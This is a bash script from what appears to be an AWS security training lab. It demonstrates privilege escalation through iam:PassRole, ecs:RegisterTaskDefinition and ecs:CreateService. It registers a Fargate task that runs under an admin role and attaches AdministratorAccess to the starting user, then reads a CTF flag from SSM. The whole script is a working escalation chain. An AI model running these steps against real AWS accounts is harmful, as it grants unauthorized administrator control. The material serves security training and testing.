#!/bin/bash

# Demo script for iam:PassRole + ecs:RegisterTaskDefinition + ecs:CreateService privilege escalation
# This scenario demonstrates how a user with PassRole, RegisterTaskDefinition, and CreateService can escalate to admin


# Disable AWS CLI paging
export AWS_PAGER=""

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Dim color for command display
DIM='\033[2m'
CYAN='\033[0;36m'

# Track attack commands for summary
ATTACK_COMMANDS=()

# Display a non-attack command with identity context
show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

# Display AND record an attack command with identity context
show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

# Configuration
STARTING_USER="pl-prod-ecs-003-to-admin-starting-user"
ADMIN_ROLE="pl-prod-ecs-003-to-admin-target-role"
TASK_DEFINITION_FAMILY="pl-ecs-003-admin-escalation"
TASK_EXECUTION_ROLE="pl-prod-ecs-003-to-admin-target-role"
SERVICE_NAME="pl-prod-ecs-003-attack-service"

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}IAM PassRole + ECS RegisterTaskDefinition + CreateService Privilege Escalation Demo${NC}"
echo -e "${GREEN}========================================${NC}\n"

# Step 1: Retrieve credentials and region from Terraform grouped outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd ../../../../../../..  # Navigate to root of terraform project

# Get the module output using the grouped output pattern
MODULE_OUTPUT=$(terraform output -json 2>/dev/null | jq -r '.single_account_privesc_one_hop_to_admin_ecs_003_iam_passrole_ecs_registertaskdefinition_ecs_createservice.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output${NC}"
    echo "Make sure you've deployed this scenario with: terraform apply"
    exit 1
fi

# Extract starting user credentials from the grouped output
STARTING_ACCESS_KEY_ID=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_access_key_id')
STARTING_SECRET_ACCESS_KEY=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_secret_access_key')
ECS_CLUSTER_NAME=$(echo "$MODULE_OUTPUT" | jq -r '.ecs_cluster_name')

if [ "$STARTING_ACCESS_KEY_ID" == "null" ] || [ -z "$STARTING_ACCESS_KEY_ID" ]; then
    echo -e "${RED}Error: Could not extract credentials from terraform output${NC}"
    exit 1
fi

# Extract readonly credentials for observation/polling steps
READONLY_ACCESS_KEY=$(terraform output -raw prod_readonly_user_access_key_id 2>/dev/null)
READONLY_SECRET_KEY=$(terraform output -raw prod_readonly_user_secret_access_key 2>/dev/null)

if [ -z "$READONLY_ACCESS_KEY" ] || [ "$READONLY_ACCESS_KEY" == "null" ]; then
    echo -e "${RED}Error: Could not find readonly credentials in terraform output${NC}"
    exit 1
fi

# Get region
AWS_REGION=$(terraform output -raw aws_region 2>/dev/null || echo "")

if [ -z "$AWS_REGION" ]; then
    echo -e "${YELLOW}Warning: Could not retrieve region from Terraform, defaulting to us-east-1${NC}"
    AWS_REGION="us-east-1"
fi

echo "Retrieved access key for: $STARTING_USER"
echo "Access Key ID: ${STARTING_ACCESS_KEY_ID:0:10}..."
echo "Region: $AWS_REGION"
echo "ECS Cluster: $ECS_CLUSTER_NAME"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

# Navigate back to scenario directory
cd - > /dev/null

# Credential switching helpers
use_starting_user_creds() {
    export AWS_ACCESS_KEY_ID="$STARTING_ACCESS_KEY_ID"
    export AWS_SECRET_ACCESS_KEY="$STARTING_SECRET_ACCESS_KEY"
    unset AWS_SESSION_TOKEN
}
use_readonly_creds() {
    export AWS_ACCESS_KEY_ID="$READONLY_ACCESS_KEY"
    export AWS_SECRET_ACCESS_KEY="$READONLY_SECRET_KEY"
    unset AWS_SESSION_TOKEN
}

# Source demo permissions library for validation restriction
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
source "$SCRIPT_DIR/../../../../../../../scripts/lib/demo_permissions.sh"

# Restrict helpful permissions during validation run
restrict_helpful_permissions "$SCRIPT_DIR/scenario.yaml"
setup_demo_restriction_trap "$SCRIPT_DIR/scenario.yaml"

# [EXPLOIT] Step 2: Configure AWS credentials with starting user
echo -e "${YELLOW}Step 2: Configuring AWS CLI with starting user credentials${NC}"
use_starting_user_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

echo "Using region: $AWS_REGION"

# Verify starting user identity
show_cmd "Attacker" "aws sts get-caller-identity --query 'Arn' --output text"
CURRENT_USER=$(aws sts get-caller-identity --query 'Arn' --output text)
echo "Current identity: $CURRENT_USER"

if [[ ! $CURRENT_USER == *"$STARTING_USER"* ]]; then
    echo -e "${RED}Error: Not running as $STARTING_USER${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Verified starting user identity${NC}\n"

# Step 3: Get account ID
echo -e "${YELLOW}Step 3: Getting account ID${NC}"
show_cmd "Attacker" "aws sts get-caller-identity --query 'Account' --output text"
ACCOUNT_ID=$(aws sts get-caller-identity --query 'Account' --output text)
echo "Account ID: $ACCOUNT_ID"
echo -e "${GREEN}✓ Retrieved account ID${NC}\n"

# [EXPLOIT] Step 4: Confirm starting principal cannot read the SSM flag
echo -e "${YELLOW}Step 4: Confirming starting principal cannot read SSM flag (expect AccessDenied)${NC}"
echo "Attempting to read the CTF flag (should fail — starting principal has no ssm:GetParameter)..."
FLAG_PARAM_NAME="/pathfinding-labs/flags/ecs-003-to-admin"
show_cmd "Attacker" "aws ssm get-parameter --name $FLAG_PARAM_NAME --region $AWS_REGION"
PROVE_CANT_OUTPUT=$(aws ssm get-parameter --name "$FLAG_PARAM_NAME" --region "$AWS_REGION" 2>&1 || true)
echo "$PROVE_CANT_OUTPUT"
if echo "$PROVE_CANT_OUTPUT" | grep -q "AccessDenied\|is not authorized"; then
    echo -e "${GREEN}✓ Confirmed: Cannot read the CTF flag without escalating (as expected)${NC}"
else
    echo -e "${RED}ERROR: Starting principal read the SSM flag without escalating.${NC}"
    echo -e "${RED}Remove ssm:GetParameter from the starting principal's Terraform IAM policy.${NC}"
    exit 1
fi
echo ""

# [OBSERVATION] Step 5: Check for attached policies (using admin creds)
echo -e "${YELLOW}Step 5: Checking current policies attached to starting user${NC}"
use_readonly_creds
echo "Listing attached policies for: $STARTING_USER"
ATTACHED_POLICIES=$(aws iam list-attached-user-policies --user-name $STARTING_USER --query 'AttachedPolicies[*].PolicyName' --output text)
if [ -z "$ATTACHED_POLICIES" ]; then
    echo "No managed policies currently attached"
else
    echo "Currently attached policies: $ATTACHED_POLICIES"
fi
echo -e "${GREEN}✓ Verified current policy state${NC}\n"
use_starting_user_creds

# [EXPLOIT] Step 6: Register ECS task definition with admin role (PassRole escalation)
echo -e "${YELLOW}Step 6: Registering ECS task definition with admin role${NC}"
echo "This is the privilege escalation vector - creating a task that uses the admin role..."
ADMIN_ROLE_ARN="arn:aws:iam::${ACCOUNT_ID}:role/${ADMIN_ROLE}"
echo "Admin Role ARN: $ADMIN_ROLE_ARN"
echo "Task Family: $TASK_DEFINITION_FAMILY"

# Create task definition JSON with malicious command
# The task will attach AdministratorAccess policy to the starting user
TASK_DEFINITION=$(cat <<EOF
{
  "family": "$TASK_DEFINITION_FAMILY",
  "networkMode": "awsvpc",
  "requiresCompatibilities": ["FARGATE"],
  "cpu": "256",
  "memory": "512",
  "taskRoleArn": "$ADMIN_ROLE_ARN",
  "executionRoleArn": "$ADMIN_ROLE_ARN",
  "containerDefinitions": [
    {
      "name": "escalation-container",
      "image": "amazon/aws-cli:latest",
      "essential": true,
      "command": [
        "iam",
        "attach-user-policy",
        "--user-name",
        "$STARTING_USER",
        "--policy-arn",
        "arn:aws:iam::aws:policy/AdministratorAccess"
      ],
      "logConfiguration": {
        "logDriver": "awslogs",
        "options": {
          "awslogs-group": "/ecs/$TASK_DEFINITION_FAMILY",
          "awslogs-region": "$AWS_REGION",
          "awslogs-stream-prefix": "ecs",
          "awslogs-create-group": "true"
        }
      }
    }
  ]
}
EOF
)

echo "Registering task definition..."
show_attack_cmd "Attacker" "aws ecs register-task-definition --region $AWS_REGION --cli-input-json \"...\""
TASK_DEF_RESULT=$(aws ecs register-task-definition \
    --region $AWS_REGION \
    --cli-input-json "$TASK_DEFINITION" \
    --output json)

if [ $? -eq 0 ]; then
    TASK_DEF_ARN=$(echo "$TASK_DEF_RESULT" | jq -r '.taskDefinition.taskDefinitionArn')
    TASK_DEF_REVISION=$(echo "$TASK_DEF_RESULT" | jq -r '.taskDefinition.revision')
    echo "Task Definition ARN: $TASK_DEF_ARN"
    echo "Revision: $TASK_DEF_REVISION"
    echo -e "${GREEN}✓ Successfully registered ECS task definition with admin role!${NC}"
else
    echo -e "${RED}Error: Failed to register task definition${NC}"
    exit 1
fi
echo ""

# [OBSERVATION] Step 7: Get the Pathfinding VPC and subnet for ECS service (using readonly creds)
echo -e "${YELLOW}Step 7: Finding network configuration for ECS service${NC}"
use_readonly_creds

# Discover the custom network deployed by the lab environment.
LAB_VPC=$(aws ec2 describe-vpcs --region "$AWS_REGION" \
  --filters "Name=tag:Name,Values=pathfinding" "Name=is-default,Values=false" \
  --query 'Vpcs[].VpcId' --output text) || exit 1

if [[ ! "$LAB_VPC" =~ ^vpc-[0-9a-f]+$ ]]; then
  echo "Expected exactly one custom pathfinding VPC. Check the account, region, and lab environment deployment." >&2
  exit 1
fi

LAB_SUBNET=$(aws ec2 describe-subnets --region "$AWS_REGION" \
  --filters "Name=vpc-id,Values=$LAB_VPC" \
    "Name=tag:Name,Values=pathfinding Operational Subnet 1" \
    "Name=map-public-ip-on-launch,Values=true" \
  --query 'Subnets[].SubnetId' --output text) || exit 1

if [[ ! "$LAB_SUBNET" =~ ^subnet-[0-9a-f]+$ ]]; then
  echo "Expected exactly one public Pathfinding Operational Subnet 1 in $LAB_VPC." >&2
  exit 1
fi

echo "Pathfinding VPC: $LAB_VPC"
echo "Public subnet: $LAB_SUBNET"
echo -e "${GREEN}✓ Network configuration identified${NC}\n"

# [EXPLOIT] Step 8: Create the ECS service
use_starting_user_creds
echo -e "${YELLOW}Step 8: Creating ECS service to escalate privileges${NC}"
echo "Cluster: $ECS_CLUSTER_NAME"
echo "Task Definition: $TASK_DEFINITION_FAMILY:$TASK_DEF_REVISION"
echo "Service Name: $SERVICE_NAME"
echo "This service will launch a task that attaches AdministratorAccess policy to: $STARTING_USER"
echo ""

show_attack_cmd "Attacker" "aws ecs create-service --region $AWS_REGION --cluster $ECS_CLUSTER_NAME --service-name $SERVICE_NAME --task-definition \"$TASK_DEFINITION_FAMILY:$TASK_DEF_REVISION\" --desired-count 1 --launch-type FARGATE --network-configuration \"awsvpcConfiguration={subnets=[$LAB_SUBNET],assignPublicIp=ENABLED}\""
CREATE_SERVICE_RESULT=$(aws ecs create-service \
    --region $AWS_REGION \
    --cluster $ECS_CLUSTER_NAME \
    --service-name $SERVICE_NAME \
    --task-definition "$TASK_DEFINITION_FAMILY:$TASK_DEF_REVISION" \
    --desired-count 1 \
    --launch-type FARGATE \
    --network-configuration "awsvpcConfiguration={subnets=[$LAB_SUBNET],assignPublicIp=ENABLED}" \
    --output json)

if [ $? -eq 0 ]; then
    SERVICE_ARN=$(echo "$CREATE_SERVICE_RESULT" | jq -r '.service.serviceArn')
    echo "Service ARN: $SERVICE_ARN"
    echo -e "${GREEN}✓ Successfully created ECS service!${NC}"
else
    echo -e "${RED}Error: Failed to create ECS service${NC}"
    exit 1
fi
echo ""

# [OBSERVATION] Step 9: Wait for service to launch task and complete (using admin creds)
echo -e "${YELLOW}Step 9: Waiting for ECS service to launch and complete task${NC}"
use_readonly_creds
echo "Monitoring service status..."

MAX_ATTEMPTS=30
ATTEMPT=0
SERVICE_STATUS="UNKNOWN"

while [ $ATTEMPT -lt $MAX_ATTEMPTS ]; do
    ATTEMPT=$((ATTEMPT + 1))

    # Get service status
    show_cmd "ReadOnly" "aws ecs describe-services --region $AWS_REGION --cluster $ECS_CLUSTER_NAME --services $SERVICE_NAME --output json"
    SERVICE_INFO=$(aws ecs describe-services \
        --region $AWS_REGION \
        --cluster $ECS_CLUSTER_NAME \
        --services $SERVICE_NAME \
        --output json 2>/dev/null)

    if [ $? -eq 0 ]; then
        SERVICE_STATUS=$(echo "$SERVICE_INFO" | jq -r '.services[0].status')
        RUNNING_COUNT=$(echo "$SERVICE_INFO" | jq -r '.services[0].runningCount')
        DESIRED_COUNT=$(echo "$SERVICE_INFO" | jq -r '.services[0].desiredCount')

        echo "Attempt $ATTEMPT: Service status: $SERVICE_STATUS (running: $RUNNING_COUNT, desired: $DESIRED_COUNT)"

        # Check if service has launched a task (must have at least one running task)
        if [ "$SERVICE_STATUS" == "ACTIVE" ] && [ "$RUNNING_COUNT" -gt 0 ]; then
            echo -e "${GREEN}✓ Service is active and task is running!${NC}"

            # Get the task ARN to monitor it
            TASK_ARN=$(aws ecs list-tasks \
                --region $AWS_REGION \
                --cluster $ECS_CLUSTER_NAME \
                --service-name $SERVICE_NAME \
                --query 'taskArns[0]' \
                --output text)

            if [ -n "$TASK_ARN" ] && [ "$TASK_ARN" != "None" ]; then
                echo "Task ARN: $TASK_ARN"
                echo "Waiting for task to complete execution..."

                # Wait for task to complete (it should finish quickly)
                TASK_WAIT=0
                MAX_TASK_WAIT=60
                while [ $TASK_WAIT -lt $MAX_TASK_WAIT ]; do
                    TASK_WAIT=$((TASK_WAIT + 1))

                    show_cmd "ReadOnly" "aws ecs describe-tasks --region $AWS_REGION --cluster $ECS_CLUSTER_NAME --tasks $TASK_ARN --output json"
                    TASK_INFO=$(aws ecs describe-tasks \
                        --region $AWS_REGION \
                        --cluster $ECS_CLUSTER_NAME \
                        --tasks $TASK_ARN \
                        --output json 2>/dev/null)

                    if [ $? -eq 0 ]; then
                        TASK_STATUS=$(echo "$TASK_INFO" | jq -r '.tasks[0].lastStatus')
                        echo "  Task status: $TASK_STATUS (wait $TASK_WAIT/$MAX_TASK_WAIT)"

                        # Check if task has stopped (completed)
                        if [ "$TASK_STATUS" == "STOPPED" ]; then
                            EXIT_CODE=$(echo "$TASK_INFO" | jq -r '.tasks[0].containers[0].exitCode')
                            echo -e "${GREEN}✓ Task completed with exit code: $EXIT_CODE${NC}"
                            break
                        fi
                    fi

                    sleep 2
                done

                if [ $TASK_WAIT -ge $MAX_TASK_WAIT ]; then
                    echo -e "${YELLOW}⚠ Warning: Task did not complete within expected time${NC}"
                fi
            fi
            break
        fi
    else
        echo "Warning: Could not describe service (attempt $ATTEMPT)"
    fi

    sleep 5
done

if [ $ATTEMPT -ge $MAX_ATTEMPTS ]; then
    echo -e "${YELLOW}⚠ Warning: Timeout waiting for service to become active${NC}"
    echo "Continuing anyway - the policy may have been attached..."
fi
echo ""

# [OBSERVATION] Step 10: Wait for IAM policy to propagate
echo -e "${YELLOW}Step 10: Waiting for IAM policy changes to propagate${NC}"
echo "IAM changes can take time to propagate across AWS infrastructure..."
sleep 15
echo -e "${GREEN}✓ IAM policy propagation complete${NC}\n"

# [OBSERVATION] Step 11: Verify policy was attached to starting user (using admin creds)
echo -e "${YELLOW}Step 11: Verifying policy attachment${NC}"
echo "Checking attached policies for: $STARTING_USER"

ATTACHED_POLICIES_AFTER=$(aws iam list-attached-user-policies \
    --user-name $STARTING_USER \
    --query 'AttachedPolicies[*].[PolicyName,PolicyArn]' \
    --output text)

if [ -z "$ATTACHED_POLICIES_AFTER" ]; then
    echo -e "${RED}⚠ Warning: No policies found attached to user${NC}"
    echo "The ECS task may not have completed successfully"
else
    echo "Currently attached policies:"
    echo "$ATTACHED_POLICIES_AFTER"

    if echo "$ATTACHED_POLICIES_AFTER" | grep -q "AdministratorAccess"; then
        echo -e "${GREEN}✓ AdministratorAccess policy successfully attached!${NC}"
    else
        echo -e "${YELLOW}⚠ AdministratorAccess not found in attached policies${NC}"
    fi
fi
echo ""

# [EXPLOIT] Step 12: Verify admin access (using starting user creds - should now have admin)
use_starting_user_creds
echo -e "${YELLOW}Step 12: Verifying administrator access${NC}"
echo "Attempting to list IAM users..."

echo -e "${YELLOW}Step 13: Escalation is proven by the CTF flag capture step (below)${NC}"
echo ""

# [EXPLOIT] Step 13: Capture the CTF flag
# The starting user now has AdministratorAccess attached, which grants ssm:GetParameter
# implicitly. Use those credentials to read the scenario flag from SSM Parameter Store.
use_starting_user_creds
echo -e "${YELLOW}Step 13: Capturing CTF flag from SSM Parameter Store${NC}"
FLAG_PARAM_NAME="/pathfinding-labs/flags/ecs-003-to-admin"
show_attack_cmd "Attacker (now admin)" "aws ssm get-parameter --name $FLAG_PARAM_NAME --query 'Parameter.Value' --output text"
FLAG_VALUE=$(aws ssm get-parameter --region "$AWS_REGION" --name "$FLAG_PARAM_NAME" --query 'Parameter.Value' --output text 2>/dev/null)

if [ -n "$FLAG_VALUE" ] && [ "$FLAG_VALUE" != "None" ]; then
    echo -e "${GREEN}✓ Flag captured: ${FLAG_VALUE}${NC}"
else
    echo -e "${RED}✗ Failed to read flag from $FLAG_PARAM_NAME${NC}"
    exit 1
fi
echo ""

# Restore helpful permissions for manual exploration
restore_helpful_permissions "$SCRIPT_DIR/scenario.yaml"

# Final summary
echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. Started as: $STARTING_USER (with iam:PassRole, ecs:RegisterTaskDefinition, ecs:CreateService)"
echo "2. Registered ECS task definition with admin role: $ADMIN_ROLE"
echo "3. Task definition configured to attach AdministratorAccess to starting user"
echo "4. Created ECS service on Fargate to execute the privilege escalation"
echo "5. ECS service launched task that attached AdministratorAccess policy to starting user"
echo "6. Achieved: Administrator Access"
echo "7. Captured CTF flag from SSM Parameter Store: $FLAG_VALUE"

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_USER → (PassRole + RegisterTaskDefinition + CreateService)"
echo "  → ECS Service with $ADMIN_ROLE → AttachUserPolicy"
echo "  → $STARTING_USER gains AdministratorAccess → Admin"
echo "  → (ssm:GetParameter) → CTF Flag"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

echo -e "\n${YELLOW}Attack Artifacts:${NC}"
echo "- ECS Task Definition: $TASK_DEFINITION_FAMILY (revision $TASK_DEF_REVISION)"
echo "- ECS Service: $SERVICE_NAME"
echo "- ECS Cluster: $ECS_CLUSTER_NAME"
echo "- Service ARN: $SERVICE_ARN"
echo "- Policy attached to user: AdministratorAccess"

echo -e "\n${RED}⚠ Warning: The starting user now has AdministratorAccess policy attached${NC}"
echo -e "${RED}⚠ The ECS service and task definition are still active${NC}"
echo ""
echo -e "${YELLOW}To clean up and restore the original state:${NC}"
echo "  run plabs cleanup or use the plabs TUI/CLI"
echo ""

# Mark demo as active for plabs tracking
touch "$(dirname "$0")/.demo_active"
